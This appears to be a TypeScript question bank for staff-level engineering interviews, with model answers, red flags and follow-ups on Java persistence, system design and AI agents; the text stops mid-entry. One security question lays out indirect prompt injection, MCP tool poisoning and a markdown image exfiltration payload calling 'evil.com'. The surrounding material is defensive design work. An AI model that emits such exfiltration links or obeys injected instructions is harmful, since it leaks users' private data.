import type { InterviewQuestion } from "../types/interview";

export const NEW_STAFF_QUESTIONS: InterviewQuestion[] = [
  // ======================== JAVA & SPRING STAFF+ UPGRADES ========================
  {
    id: "js-adv-hikari-jpa-locking",
    track: "java-spring",
    level: "advanced",
    subtopic: "High-Performance Persistence",
    title: "HikariCP Pool Exhaustion, Disabling OSIV & Choosing JPA Locking Strategies",
    prompt:
      "During a flash sale, your Spring Boot 3 Order Service hits `HikariPool-1 - Connection is not available, request timed out after 30000ms` while PostgreSQL CPU sits at 95%. A teammate suggests increasing `maximum-pool-size` from 20 to 200. Diagnose why that will make things worse, explain OSIV's role, and choose the right locking strategy for hot inventory rows.",
    interviewerIntent:
      "Tests Vlad Mihalcea-level JPA/HikariCP mastery: pool sizing physics, transaction scope hygiene, and SQL concurrency primitives.",
    expectedConcepts: [
      "Oversized connection pools worsen DB context switching and lock contention",
      "Disable spring.jpa.open-in-view=false to release JDBC connections after @Transactional",
      "Never run remote HTTP/Kafka calls inside @Transactional boundaries",
      "Optimistic @Version vs Pessimistic FOR UPDATE vs Atomic conditional SQL UPDATE",
      "HikariCP leak-detection-threshold, fast connection-timeout, and PgBouncer multiplexing",
    ],
    recommendedLanguage: "java",
    starterTemplate: `// Refactor to prevent HikariCP exhaustion & hot-row overselling\n@Transactional\npublic Order placeOrder(OrderRequest req) {\n  Inventory item = inventoryRepo.findById(req.skuId()).orElseThrow();\n  paymentHttpClient.charge(req); // BUG: remote HTTP inside DB transaction!\n  item.decrement(req.qty());\n  return orderRepo.save(Order.from(req));\n}`,
    estimatedMinutes: 25,
    seniorAnswer:
      "I would keep HikariCP sized moderately (around 10–20 connections per instance), disable `spring.jpa.open-in-view=false` so connections aren't held during JSON serialization, and move the `paymentHttpClient.charge()` call outside the `@Transactional` block so DB connections are held for milliseconds rather than seconds. For inventory decrement, I'd use pessimistic locking (`@Lock(PESSIMISTIC_WRITE)`) or an atomic `UPDATE inventory SET qty = qty - :n WHERE sku_id = :id AND qty >= :n`.",
    staffUpgrade:
      "At Staff+ scale, I frame this using queuing theory and Postgres internals: 200 connections × 20 pods = 4,000 backends thrashing OS scheduling and LWLock contention on Postgres. I cap per-pod HikariCP pools using `(DB cores * 2) + spindles` divided across pods (or introduce PgBouncer in transaction pooling mode), set `connection-timeout: 3000ms` to fail fast with backpressure, enable `leak-detection-threshold`, and switch write paths to a reservation state machine (`PENDING` -> external payment with idempotency key -> `CONFIRMED` + async expiration sweeper). For ultra-hot flash-sale SKUs, I shard inventory counters or reserve atomically in Redis Lua before async DB settlement.",
    redFlags: [
      "Suggesting `maximum-pool-size: 200` as a quick fix without analyzing DB core saturation.",
      "Leaving external HTTP/gRPC calls inside `@Transactional`.",
      "Using `@Version` optimistic locking on a single hot flash-sale SKU (causes massive retry storms).",
    ],
    followUpProbes: [
      "How does `GenerationType.IDENTITY` silently break Hibernate JDBC batching, and what should you use instead?",
      "If you introduce PgBouncer in transaction-pooling mode, what PostgreSQL/JDBC features break (e.g., server-side prepared statements)?",
      "How do you prevent deadlocks when an order reserves 3 different SKUs inside one transaction?",
    ],
    tradeOffs: [
      "Atomic SQL `UPDATE ... WHERE qty >= :n` avoids Hibernate entity fetch & lock wait, but bypasses 1st-level cache and JPA lifecycle callbacks.",
      "Pessimistic `FOR UPDATE` guarantees zero retry storms under contention, but requires strict deterministic lock ordering (sort SKU IDs ascending) to prevent deadlocks.",
    ],
    sourceLabel: "Vlad Mihalcea — High-Performance Java Persistence",
    sourceUrl: "https://vladmihalcea.com/",
  },
  {
    id: "js-adv-modulith-observability-springai",
    track: "java-spring",
    level: "advanced",
    subtopic: "Modern Spring Boot 3 Architecture",
    title: "Modular Monolith (Spring Modulith), OpenTelemetry & Enterprise Spring AI",
    prompt:
      "Your VP of Engineering wants to split a 12-engineer Spring Boot monolith into 18 microservices and embed an LLM incident-triage copilot. Make an architectural recommendation comparing a Spring Modulith Modular Monolith vs. premature microservices, design Spring Boot 3 Micrometer/OpenTelemetry observability, and outline how you'd integrate Spring AI cleanly.",
    interviewerIntent:
      "Evaluates Principal Java architectural judgment (Conway's Law, modularity vs deployment boundaries, observability cardinality, Spring AI Advisors).",
    expectedConcepts: [
      "Spring Modulith logical module verification & transactional Event Publication Registry",
      "Micrometer Observation API exporting unified Prometheus metrics + W3C OpenTelemetry traces",
      "Avoiding high-cardinality labels (userId/requestId) in Prometheus metrics",
      "Resilience4j layering: TimeLimiter -> Bulkhead -> CircuitBreaker -> jittered Retry",
      "Spring AI ChatClient, Advisors (RAG/guardrails/audit), structured Java record outputs & MCP",
    ],
    recommendedLanguage: "java",
    estimatedMinutes: 25,
    seniorAnswer:
      "With only 12 engineers, 18 microservices would create massive operational overhead. I recommend a Spring Modulith modular monolith with enforced package boundaries and internal domain events. For observability, use Spring Boot 3 Actuator + Micrometer Tracing with OpenTelemetry OTLP exporter. For the AI triage assistant, use Spring AI `ChatClient` with a `VectorStore` RAG advisor and Resilience4j timeouts/circuit breakers.",
    staffUpgrade:
      "I anchor the recommendation in team topology (Conway's Law) and reversibility: microservices solve independent scaling and organizational autonomy across 50+ engineers, whereas Spring Modulith gives 90% of the decoupling (verified via `ApplicationModules.verify()` in CI plus built-in transactional Outbox event publication) at 10% of the operational tax, while keeping extraction seams ready for the 1–2 services that truly need independent scaling. For observability, I enforce strict low-cardinality metric labels while attaching `tenantId`, `traceId`, and LLM token/cost attributes to OpenTelemetry spans. For Spring AI, I wrap external model calls in a dedicated Bulkhead + TimeLimiter + fallback runbook heuristic, mapping outputs strictly to immutable Java `record` schemas.",
    redFlags: [
      "Blindly agreeing to create 18 microservices for a 12-person team.",
      "Tagging Prometheus metrics with `userId` or `alertId` (cardinality explosion).",
      "Calling an LLM synchronously on a critical request path without bulkhead isolation or token/latency budgets.",
    ],
    followUpProbes: [
      "When WOULD you extract a module out of a Spring Modulith into a standalone microservice?",
      "In what order should Resilience4j Retry, CircuitBreaker, Bulkhead, and TimeLimiter wrap a downstream LLM API call?",
    ],
    tradeOffs: [
      "Modular monolith shares a single release train and JVM failure domain, so teams need fast CI (<8 min) and strict Bulkhead isolation for risky dependencies.",
    ],
    sourceLabel: "Spring.io & Reflectoring.io Architecture Guides",
    sourceUrl: "https://spring.io/projects/spring-ai",
  },

  // ======================== SYSTEM DESIGN STAFF+ UPGRADES ========================
  {
    id: "sd-adv-staff-migration-multiregion",
    track: "system-design",
    level: "advanced",
    subtopic: "Staff+ Operations & Migration",
    title: "Multi-Region Active-Active vs. Active-Passive & Zero-Downtime 50TB Migration",
    prompt:
      "Your B2B SaaS platform runs on a single-region PostgreSQL monolith (50TB, 40k RPS) in `us-east-1`. Enterprise customers now demand EU data residency, RPO < 5 seconds, RTO < 2 minutes, and you must migrate billing/ledger tables into a dedicated service with zero downtime. Design the multi-region topology and the exact migration plan.",
    interviewerIntent:
      "Quintessential Staff/Principal System Design probe testing real-world multi-region consistency physics, GDPR geo-pinning, cost awareness, and live migration discipline.",
    expectedConcepts: [
      "Active-Passive Warm Standby vs Geo-Pinned Active-Active vs Global Consensus (Spanner)",
      "GDPR data residency via tenant home-region routing table (cell architecture)",
      "Expand-and-Contract schema evolution with zero breaking changes",
      "Debezium CDC WAL streaming + throttled backfill (vs brittle application dual-writes)",
      "Shadow-read parity verifier, progressive canary cutover, and reverse-CDC rollback",
    ],
    recommendedLanguage: "architecture",
    starterTemplate: `1. Multi-Region Topology (US vs EU Residency, RPO/RTO, Cost):\n\n2. Cell / Tenant Routing Layer:\n\n3. 5-Phase Zero-Downtime Migration (Expand -> CDC -> Parity -> Cutover -> Contract):\n\n4. Rollback Plan & Failure Modes:`,
    estimatedMinutes: 35,
    isRfcDefense: true,
    seniorAnswer:
      "I would deploy regional cells in `us-east-1` and `eu-central-1` with a global routing layer pinning EU tenants to EU databases for GDPR compliance, and use Aurora Global Database / async read replicas in a secondary region per geography for RPO < 5s and RTO < 2 min. For migrating the billing tables, I'd use the Strangler Fig pattern with Debezium CDC streaming changes into the new Billing Service DB, verify consistency via shadow reads, and gradually shift traffic.",
    staffUpgrade:
      "I make the consistency and cost physics explicit: global cross-continent Active-Active writes over Raft/Paxos add 80–150ms WAN RTT and ~3x cost, which violates B2B API latency SLAs and GDPR residency. Instead, I design a **Geo-Pinned Cell Architecture**: each tenant has a home region (US or EU) backed by an intra-continent Warm Standby failover region (e.g., `eu-central-1` -> `eu-west-1`) achieving <1s storage replication (RPO < 5s) and <60s automated failover (RTO < 2m) while keeping PII strictly inside legal boundaries. For the 50TB migration, I reject app-level dual-writes (partial failure drift) and run: (1) Expand additive schema, (2) Debezium CDC + throttled chunked backfill capped at <15% primary IOPS, (3) 72-hour continuous shadow-read parity audit requiring 0.000% diff, (4) progressive read cutover (1%->100%) then atomic write flip with **reverse-CDC enabled** so we can roll back instantaneously with zero data loss.",
    redFlags: [
      "Proposing cross-continent synchronous Active-Active without acknowledging 100ms+ WAN RTT or GDPR residency violations.",
      "Dual-writing from application code without reconciliation or rollback safety.",
      "Running an unthrottled `SELECT *` backfill against a live 50TB primary database.",
    ],
    followUpProbes: [
      "What happens during the exact 200ms window when you flip writes from the monolith to the new Billing Service—how do you guarantee no in-flight transactions are lost or split?",
      "If a customer moves headquarters from US to EU, how does your cell router migrate their tenant data?",
    ],
    tradeOffs: [
      "Geo-Pinned Cells eliminate cross-continent write latency and simplify GDPR, at the cost of cross-tenant global analytics requiring an async regional aggregation pipeline.",
    ],
    sourceLabel: "Hello Interview & Software Architecture: The Hard Parts",
    sourceUrl: "https://www.hellointerview.com/",
  },
  {
    id: "sd-adv-rfc-defense-monolith-vs-micro",
    track: "system-design",
    level: "advanced",
    subtopic: "Principal RFC & Strategy Defense",
    title: "RFC Defense: Resolving a Cross-Org Architectural Deadlock Under Ambiguity",
    prompt:
      "Two Staff engineers on sister teams are deadlocked: Team A insists on rewriting the core checkout service in Go + Kafka microservices immediately (9-month timeline); Team B insists on staying in the existing Java/Spring monolith forever despite weekly deploy freezes and coupling outages. As Principal Engineer, write and defend your RFC strategy to unblock Q3 revenue goals while fixing root-cause coupling.",
    interviewerIntent:
      "Classic Staff/Principal Architecture Defense & Influence Without Authority scenario testing pragmatism, reversibility, data-driven alignment, and incremental execution.",
    expectedConcepts: [
      "Separating business/SLO pain from technology-resume bias (Go rewrite fallacy)",
      "Measuring actual bottlenecks first (CI time, shared DB tables, flaky tests, deploy queue)",
      "Incremental Modularization (Strangler Fig / Spring Modulith) delivering value in weeks, not 9 months",
      "One-way vs two-way door analysis + explicit trigger metrics for future service extraction",
      "Stakeholder alignment via shared RFC, time-boxed spike, and written ADR",
    ],
    recommendedLanguage: "spec",
    starterTemplate: `# RFC: Unblocking Checkout Velocity & Reliability\n## Problem & Quantified Baseline:\n## Options Considered (A: Full Go Rewrite | B: Status Quo | C: Incremental Strangler + Modulith):\n## Decision & Accepted Trade-Offs:\n## Revisit Triggers & 90-Day Milestones:`,
    estimatedMinutes: 30,
    isRfcDefense: true,
    seniorAnswer:
      "I would advise against a 9-month full rewrite in a new language (Go) because rewrites freeze feature delivery and carry huge operational risk. Instead, I'd propose keeping Java/Spring, enforcing modular boundaries, fixing CI/CD deploy bottlenecks, and extracting only the highest-contention checkout component via Strangler Fig once boundaries are clean.",
    staffUpgrade:
      "I reframe the debate from 'Go vs Java' to measurable engineering constraints: (1) pull 90 days of incident postmortems and DORA metrics to prove whether outages stem from JVM runtime limits or shared mutable DB tables and slow 45-minute CI; (2) write a concise 2-page RFC comparing all 3 options on Q3 revenue risk, hiring/on-call cognitive load (maintaining 2 stacks), and reversibility; (3) champion Option C—decouple the Checkout DB schema and enforce Spring Modulith boundaries inside 4 weeks (unlocking independent deploys and cutting CI to <8 min), then extract Checkout as a standalone service ONLY if independent scaling or team autonomy hits our explicit ADR threshold (e.g., >5x load asymmetry or >3 squads blocked on release train). This gives Team A a real architectural path forward without betting Q3 revenue on a risky big-bang rewrite.",
    redFlags: [
      "Pulling rank ('As Principal I overrule both of you') instead of building alignment through objective data and written trade-offs.",
      "Endorsing a 9-month rewrite in a new language without demonstrating why the current runtime is the bottleneck.",
    ],
    followUpProbes: [
      "What if Team A's Staff engineer escalates to the VP claiming your incremental approach is 'just kicking the can down the road'?",
      "How do you measure 60 days later whether your RFC actually worked?",
    ],
    tradeOffs: [
      "Incremental modularization requires sustained architectural discipline (ArchUnit/schema ownership guards) so the monolith doesn't re-tangle.",
    ],
    sourceLabel: "StaffEng.com — RFCs & Technical Strategy",
    sourceUrl: "https://staffeng.com/",
  },

  // ======================== AI AGENTS (SENIOR -> PRINCIPAL) ========================
  {
    id: "agent-int-workflow-vs-agent",
    track: "agentic-ai",
    level: "intermediate",
    subtopic: "Agentic Architecture Patterns",
    title: "Deterministic LLM Workflows vs. Autonomous Agents: Designing a Support Copilot",
    prompt:
      "Your company wants to automate 60% of SaaS customer support tickets (billing refunds, bug triage, account permissions, and API troubleshooting). A PM asks you to 'build an autonomous multi-agent swarm.' Explain when you would use deterministic workflows vs. autonomous agents, design the end-to-end architecture, and bound latency, cost, and compounding errors.",
    interviewerIntent:
      "Tests Anthropic's core engineering discipline: choosing composable workflows over hype-driven autonomous loops, plus ACI tool design and reliability math.",
    expectedConcepts: [
      "Deterministic Workflows (Routing, Chaining, Parallelization, Evaluator-Optimizer) vs Autonomous Agents",
      "Compounding per-step error probability (e.g. 0.95^10 = 60%) justifying bounded steps",
      "Router classifying intent -> fast deterministic workflow for billing/permissions; bounded ReAct agent only for open-ended API debugging",
      "Hard execution budgets (max steps, max tokens, wall-clock timeout, per-tool timeouts)",
      "ACI (Agent-Computer Interface): crisp tool schemas, structured errors, and human escalation path",
    ],
    recommendedLanguage: "architecture",
    starterTemplate: `1. Ticket Triage Router (Workflow vs Agent Decision):\n\n2. Deterministic Paths (Billing / Permissions + HITL):\n\n3. Bounded Autonomous Path (API Debugging ReAct Loop):\n\n4. Reliability Math, Budgets & Fallback Escalation:`,
    estimatedMinutes: 25,
    seniorAnswer:
      "I wouldn't use an autonomous multi-agent swarm for all tickets. Instead, I'd place a fast Router model upfront: predictable flows like billing refunds or password/permission requests follow deterministic code-orchestrated workflows with strict policy checks and human approval above thresholds. Only open-ended API troubleshooting—where the sequence of log lookups and doc searches isn't known upfront—uses a bounded ReAct agent with max 6 steps and explicit timeouts.",
    staffUpgrade:
      "I quantify why restraint wins: if an unverified 10-step agent achieves 93% accuracy per step, end-to-end reliability collapses to `0.93^10 = 48%`, which is unacceptable for billing. I design a hybrid tiered architecture: (1) Cheap fast Router (p95 <300ms) classifies into deterministic workflows (80% of volume: fixed step chain + schema-validated tool calls + parallel PII/policy guardrail) vs. bounded diagnostic agent (20% of volume: max 6 turns, 16k token cap, structured ACI tool responses returning paginated summaries, not raw JSON dumps); (2) Low-confidence or high-value actions (> $250 refund) smoothly hand off to human agents with a pre-filled diagnostic summary. This hits >92% resolution quality at 1/5th the token cost of a swarm.",
    redFlags: [
      "Designing a 6-agent autonomous debate loop for simple deterministic ticket routing.",
      "Failing to set max-iteration, timeout, and token-spend caps on autonomous loops.",
      "Letting an autonomous agent issue unbounded financial refunds without deterministic policy thresholds.",
    ],
    followUpProbes: [
      "How do you handle a flaky downstream Billing API that returns HTTP 503 mid-loop without causing the agent to hallucinate that the refund succeeded?",
      "How do you design tool error messages so the LLM fixes bad parameters instead of retrying the exact same broken call 5 times?",
    ],
    tradeOffs: [
      "Deterministic workflows require upfront engineering per intent family, whereas autonomous agents adapt to novel intents at the cost of higher variance and token spend.",
    ],
    sourceLabel: "Anthropic — Building Effective Agents",
    sourceUrl: "https://www.anthropic.com/engineering/building-effective-agents",
  },
  {
    id: "agent-adv-state-mcp-architecture",
    track: "agentic-ai",
    level: "advanced",
    subtopic: "Stateful Runtimes, Memory & MCP",
    title: "Durable Multi-Step Agent Runtime, Long-Running HITL & Scaling 150+ MCP Tools",
    prompt:
      "Design an enterprise Ops Agent that investigates production alerts across Datadog, GitHub, Kubernetes, Jira, and Postgres (150+ total tools across 8 MCP servers), proposes a remediation PR or rollback, pauses for an on-call engineer's Slack approval (which may take 4 hours), and resumes safely even if your agent pods restart.",
    interviewerIntent:
      "Staff/Principal agent systems round: durable execution/checkpointing, idempotent side effects, MCP scaling without context bloat, and memory tiering.",
    expectedConcepts: [
      "Checkpointed state machine (LangGraph / durable workflow) persisted in Postgres after every step",
      "Async Human-in-the-Loop (HITL) interrupt releasing worker compute during 4-hour wait",
      "Idempotency keys on all mutating tool calls (PR creation, rollback, Jira update)",
      "Solving MCP 150-tool schema bloat: scoped specialist subagents, lazy tool discovery, or code execution with MCP",
      "3-tier memory separation (compacted Working Context, Episodic incident traces, Semantic runbook store)",
    ],
    recommendedLanguage: "architecture",
    starterTemplate: `1. Durable Execution & Crash Recovery (Checkpointing + Idempotency):\n\n2. 4-Hour Human-in-the-Loop Slack Approval Flow:\n\n3. Scaling 150+ MCP Tools Without Context Window Bloat:\n\n4. Memory Architecture (Working vs Episodic vs Semantic):`,
    estimatedMinutes: 35,
    seniorAnswer:
      "I'd model the Ops Agent as a stateful graph (e.g., LangGraph) backed by a PostgreSQL checkpointer so every node transition is persisted. When remediation needs approval, the graph calls an interrupt, sends an interactive Slack message with a correlation token, and exits compute. When the on-call clicks Approve 4 hours later, a webhook resumes the thread from the saved checkpoint using idempotent tool calls. To avoid dumping 150 MCP tools into one prompt, I'd group tools into scoped specialist subagents (Observability, Git, K8s).",
    staffUpgrade:
      "I address all four Staff+ failure modes: (1) **Durability & Side-Effect Safety**: every state transition commits to Postgres with a deterministic `step_id` and `idempotency_key`; if a pod crashes right after calling `k8s.rollback()`, replay checks the persisted tool ledger instead of executing twice; (2) **MCP Context Economics**: loading 150 tool schemas eats ~35k input tokens/turn and ruins selection accuracy—I combine scoped subagents (<=10 tools each) with **code execution over MCP** inside an ephemeral sandbox so agents filter 10,000 Datadog log lines in Python/TS and return only a 300-token anomaly summary to working memory; (3) **Stale State Check on Resume**: after a 4-hour Slack approval wait, the resume node MUST re-verify cluster state (`precondition_check`) before executing rollback so it doesn't undo a manual fix made in the meantime; (4) **Episodic Memory**: store verified post-incident resolution summaries scoped by service so future alerts retrieve proven runbooks.",
    redFlags: [
      "Keeping an HTTP connection or thread blocked for 4 hours waiting on Slack approval.",
      "Passing all 150 MCP tool schemas and raw 50KB log dumps directly into the LLM prompt on every turn.",
      "Blindly executing a 4-hour-old remediation plan without re-checking current production state upon resume.",
    ],
    followUpProbes: [
      "How do you handle context compaction when a complex investigation hits 80% of the context window without losing critical error IDs or rollback constraints?",
      "When would you use A2A (Agent-to-Agent) vs. MCP in this architecture?",
    ],
    tradeOffs: [
      "Code execution with MCP drastically cuts token cost and improves data filtering, but introduces sandbox latency and microVM security infrastructure.",
    ],
    sourceLabel: "Model Context Protocol Spec & Anthropic MCP Engineering",
    sourceUrl: "https://www.anthropic.com/engineering/code-execution-with-mcp",
  },
  {
    id: "agent-adv-evals-observability",
    track: "agentic-ai",
    level: "advanced",
    subtopic: "Agent Evaluation & Economics",
    title: "Building a Production LLM & Agent Evaluation Harness, CI Gate & Cost Telemetry",
    prompt:
      "Your team's SQL-and-Analytics AI Agent works great in demos, but every time someone tweaks the system prompt or upgrades the underlying model, subtle regressions break revenue queries in production—and LLM API bills jumped 4x this month. Design the complete evaluation harness, CI/CD release gate, observability stack, and cost optimization plan.",
    interviewerIntent:
      "Tests Hamel Husain / OpenAI Evals rigor: error analysis, deterministic + trajectory evals, calibrated binary judges, OpenTelemetry tracing, and unit economics.",
    expectedConcepts: [
      "Error Analysis first: reading real traces to build a failure-mode taxonomy",
      "3-tier eval pyramid: PR code assertions, offline golden trajectory dataset, online trace sampling",
      "Evaluating intermediate tool-call trajectory (not just final text output)",
      "Binary Pass/Fail LLM-as-a-Judge calibrated against human SME labels (precision/recall)",
      "Cost/latency levers: prompt prefix caching, tiered model routing, step/token caps, semantic caching",
    ],
    recommendedLanguage: "python",
    starterTemplate: `# Outline your 3-tier eval pipeline & cost telemetry schema\n# 1. PR Deterministic Assertions:\n# 2. Offline Golden Trajectory Dataset & Binary Judge Calibration:\n# 3. Online OpenTelemetry Spans & Cost Controls:`,
    estimatedMinutes: 30,
    seniorAnswer:
      "First, I'd inspect 50–100 failed production traces to catalog concrete failure modes (wrong table join, timezone bug, hallucinated column, excess retries). Next, I'd build a versioned golden dataset of 150 real queries with expected SQL results and tool trajectories. On every PR, run fast deterministic assertions (SQL executes cleanly on a test schema, returns matching rows, obeys step cap) plus a binary LLM-as-a-Judge for explanation faithfulness. For the 4x bill spike, add OpenTelemetry token attribution per step, enable prompt prefix caching, and route simple queries to a smaller model.",
    staffUpgrade:
      "I treat prompt and model changes identically to production code releases: (1) **Golden Suite & Statistical Gating**: run each golden case 3x (`pass@1` and `pass^3` consistency) so non-deterministic variance doesn't hide regressions—block release if accuracy drops >1% or p95 token cost rises >15%; (2) **Judge Calibration**: validate every binary LLM-as-a-Judge against 50 human-labeled SME examples, requiring >=90% TPR/TNR before trusting it in CI; (3) **Unit Economics Instrumentation**: emit OpenTelemetry spans (`gen_ai.usage.input_tokens`, `cached_tokens`, `tool_retries`, `cost_usd`) to uncover why bills spiked 4x (commonly unbounded retry loops or cache-busting dynamic timestamps placed at the top of the system prompt!). Moving volatile context to the end of the prompt restores 80%+ prefix cache hits immediately.",
    redFlags: [
      "Relying on uncalibrated 1–5 star 'vibe scores' from an LLM judge with no human baseline.",
      "Putting current timestamp (`Now: 2026-12-18T11:45:12Z`) on line 1 of the system prompt—silently destroying prompt prefix caching on every single call!",
      "Only checking final prose without verifying actual SQL execution results or tool-call efficiency.",
    ],
    followUpProbes: [
      "How do you catch subtle silent regressions in production when users don't click the thumbs-down button?",
      "What is the difference between `pass@k` and `pass^k`, and which one matters more for enterprise agents?",
    ],
    tradeOffs: [
      "Running multi-trial (`pass^3`) offline evals triples CI eval cost, so split fast deterministic PR smoke tests from full nightly/pre-release benchmark runs.",
    ],
    sourceLabel: "Hamel Husain — LLM Evals & OpenAI Evals Cookbook",
    sourceUrl: "https://hamel.dev/blog/posts/evals/",
  },
  {
    id: "agent-adv-security-sandboxing",
    track: "agentic-ai",
    level: "advanced",
    subtopic: "Agentic Security (OWASP Top 10)",
    title: "Securing an Enterprise AI Agent Against Prompt Injection, Tool Poisoning & Exfiltration",
    prompt:
      "Your enterprise Knowledge & Action Agent reads customer emails, internal Confluence docs, and external web pages, and can invoke tools to query CRM records, send Slack messages, and run Python data-analysis scripts. Your CISO blocks launch citing prompt injection and data exfiltration risks. Design a defense-in-depth security architecture that wins CISO sign-off.",
    interviewerIntent:
      "Principal-level OWASP Agentic AI security architecture: breaking the Lethal Trifecta, deterministic policy enforcement, microVM sandboxing, and MCP supply-chain hardening.",
    expectedConcepts: [
      "Lethal Trifecta: Private Data + Untrusted Input + External Action/Exfiltration",
      "System prompts are NOT a security boundary—controls must be deterministic in code",
      "Per-user OAuth/OBO scoped credentials (never shared admin service account)",
      "PreToolUse deterministic policy engine + Human-in-the-Loop for external writes/egress",
      "Ephemeral Firecracker/gVisor sandbox with zero host secrets & strict egress allowlist + markdown image sanitization",
    ],
    recommendedLanguage: "architecture",
    starterTemplate: `1. Threat Model (OWASP Agentic Top 10 & Lethal Trifecta):\n\n2. Deterministic Authorization & Per-User RBAC (PreToolUse Gate):\n\n3. Python Execution Sandbox & Network Egress Isolation:\n\n4. MCP Supply-Chain Pinning, Markdown Exfiltration Defense & Audit Logs:`,
    estimatedMinutes: 30,
    isRfcDefense: true,
    seniorAnswer:
      "Because the agent ingests untrusted emails and web pages, we must assume indirect prompt injection will succeed at the LLM layer. I would enforce invoking-user RBAC/OAuth tokens on every CRM/Confluence tool call, execute Python scripts inside an isolated ephemeral container with no internet access or host credentials, require explicit human confirmation before sending Slack messages or mutating external systems, and log every tool invocation for security audit.",
    staffUpgrade:
      "I present a CISO-ready **Zero-Trust Agentic Control Plane** explicitly breaking the Lethal Trifecta: (1) **Capability & Taint Separation**: tag context loaded from untrusted sources (customer emails, web pages) as tainted; once a session ingests tainted external content, the deterministic policy engine automatically downgrades egress/write capabilities to require explicit human-in-the-loop diff approval; (2) **Deterministic PreToolUse Gateway**: validates OBO user JWT scopes, tenant IDs, and argument schemas outside the LLM; (3) **MicroVM Compute Sandbox**: Python runs in an ephemeral Firecracker microVM with zero mounted secrets, read-only rootfs, CPU/RAM cgroups, and denied egress; (4) **Subtle Exfiltration Closures**: strip external image/link rendering in UI markdown (blocking `![track](https://evil.com?leak=...)` exfiltration), pin internal MCP server versions/digests against tool-description poisoning, and stream immutable OpenTelemetry security audit trails to SIEM.",
    redFlags: [
      "Claiming 'a prompt-injection classifier or stronger system prompt' is sufficient by itself.",
      "Running `exec(python_code)` inside the main application container or Kubernetes pod with IAM/env secrets mounted.",
      "Overlooking markdown image-link exfiltration or indirect prompt injection hidden inside Confluence/PDF attachments.",
    ],
    followUpProbes: [
      "How does an attacker exfiltrate CRM secrets purely through the agent's rendered UI reply even if you block all outbound write tools?",
      "What is an MCP 'rug pull' or tool-poisoning attack, and how do you prevent it?",
    ],
    tradeOffs: [
      "Taint-based HITL approval adds user friction on mixed internal+external workflows, so reserve friction strictly for mutating or external-egress actions while keeping read-only analysis seamless.",
    ],
    sourceLabel: "OWASP Top 10 for LLM & Agentic Applications",
    sourceUrl: "https://genai.owasp.org/",
  },
  {
    id: "agent-int-multi-agent-rag-routing",
    track: "agentic-ai",
    level: "intermediate",
    subtopic: "Agentic RAG & Handoffs",
    title: "Agentic RAG vs. Standard RAG & Designing Clean Multi-Agent Handoffs",
    prompt:
      "A standard vector-RAG pipeline over your company's 2M engineering docs and Postgres schemas fails whenever users ask multi-hop questions ('Which microservices calling Payment API v1 had p99 spikes after Tuesday's deploy?'). Redesign it using Agentic RAG and explain how you structure clean specialist handoffs without losing context.",
    interviewerIntent:
      "Tests practical transition from naive single-shot RAG to multi-step query decomposition, hybrid retrieval, and typed handoff contracts.",
    expectedConcepts: [
      "Why single-shot vector RAG fails on multi-hop relational + temporal queries",
      "Agentic RAG: query decomposition, hybrid search (BM25 + Vector + structured SQL/graph tools), self-critique",
      "Typed Handoff Contracts (OpenAI Agents SDK / LangGraph) passing structured state instead of raw chat dumps",
      "Strict ACL pre-filtering before retrieval to prevent cross-team data leakage",
      "Latency control via parallel tool calls & max retrieval hop limits (<=3 hops)",
    ],
    recommendedLanguage: "architecture",
    estimatedMinutes: 25,
    seniorAnswer:
      "Single-shot vector similarity cannot join a deployment log, a service dependency graph, and latency metrics. I'd upgrade to Agentic RAG where a planner decomposes the query into structured tool calls: query the service catalog/graph for Payment API v1 callers, query deploy history for Tuesday, and query metrics for those services—running independent lookups in parallel with a max 3-hop cap and strict per-user ACL pre-filtering.",
    staffUpgrade:
      "I separate **Retrieval Mechanics** from **Orchestration**: keep deterministic hybrid search (BM25 + dense vector + cross-encoder rerank with pre-filtered ACLs) as a fast reusable tool, while giving the orchestrator typed structured tools (`query_service_graph`, `query_deploy_events`, `query_metrics`). For multi-specialist handoffs, pass a strict typed Handoff Payload (`goal`, `verifiedFacts`, `openQuestions`, `authContext`) rather than dumping 20 raw conversation messages across agents—preventing context pollution and keeping p99 under 3 seconds via parallel fan-out and streaming progress tokens.",
    redFlags: [
      "Post-filtering document ACLs *after* top-k vector retrieval (leaks existence or starves results).",
      "Letting an agentic RAG loop issue unlimited sequential searches (15-second latency).",
    ],
    followUpProbes: [
      "How do you verify that every factual claim in the final synthesized answer is actually grounded in retrieved tool outputs?",
    ],
    tradeOffs: [
      "Agentic RAG boosts multi-hop recall dramatically over single-shot RAG, at the cost of 2–3x TTFT unless independent tool calls are parallelized.",
    ],
    sourceLabel: "OpenAI Agents SDK & Anthropic Agent Patterns",
    sourceUrl: "https://www.anthropic.com/engineering/building-effective-agents",
  },

  // ======================== AI-SDLC (SENIOR -> PRINCIPAL) ========================
  {
    id: "aisdlc-int-dora-metrics",
    track: "agentic-ai",
    level: "intermediate",
    subtopic: "AI-First Delivery & DORA",
    title: "Measuring AI-SDLC ROI & Fixing the DORA Speed-vs-Stability Paradox",
    prompt:
      "Six months after rolling out AI coding assistants to 150 engineers, code volume is up 45%—but PR review wait times doubled, production rollbacks rose 22%, and senior engineers complain of 'reviewing AI slop.' Using DORA and Thoughtworks AI-First Software Delivery principles, diagnose what happened and design your 60-day turnaround plan.",
    interviewerIntent:
      "Tests real-world Staff+ engineering leadership: spotting vanity metrics, diagnosing downstream bottlenecks, and applying deterministic SDLC guardrails.",
    expectedConcepts: [
      "DORA Speed-vs-Stability Paradox: AI amplifies weak testing and review processes",
      "Vanity metrics (LOC/acceptance %) vs outcome metrics (Lead Time, CFR, Rework Rate, PR size p90)",
      "Enforcing small-batch PR limits & stacked diffs even with coding agents",
      "Shifting verification left: fast deterministic CI, contract tests, AI pre-review static checks",
      "Strengthening spec clarity before coding to eliminate misdirected AI diffs",
    ],
    recommendedLanguage: "spec",
    estimatedMinutes: 25,
    seniorAnswer:
      "Code volume is a vanity metric—faster generation without stronger verification shifted the bottleneck to PR review and increased Change Failure Rate. I would replace LOC metrics with DORA metrics + Rework Rate, cap PR sizes (<400 LOC), require passing automated tests + static analysis before human review, and run a short spec check before large AI-assisted changes.",
    staffUpgrade:
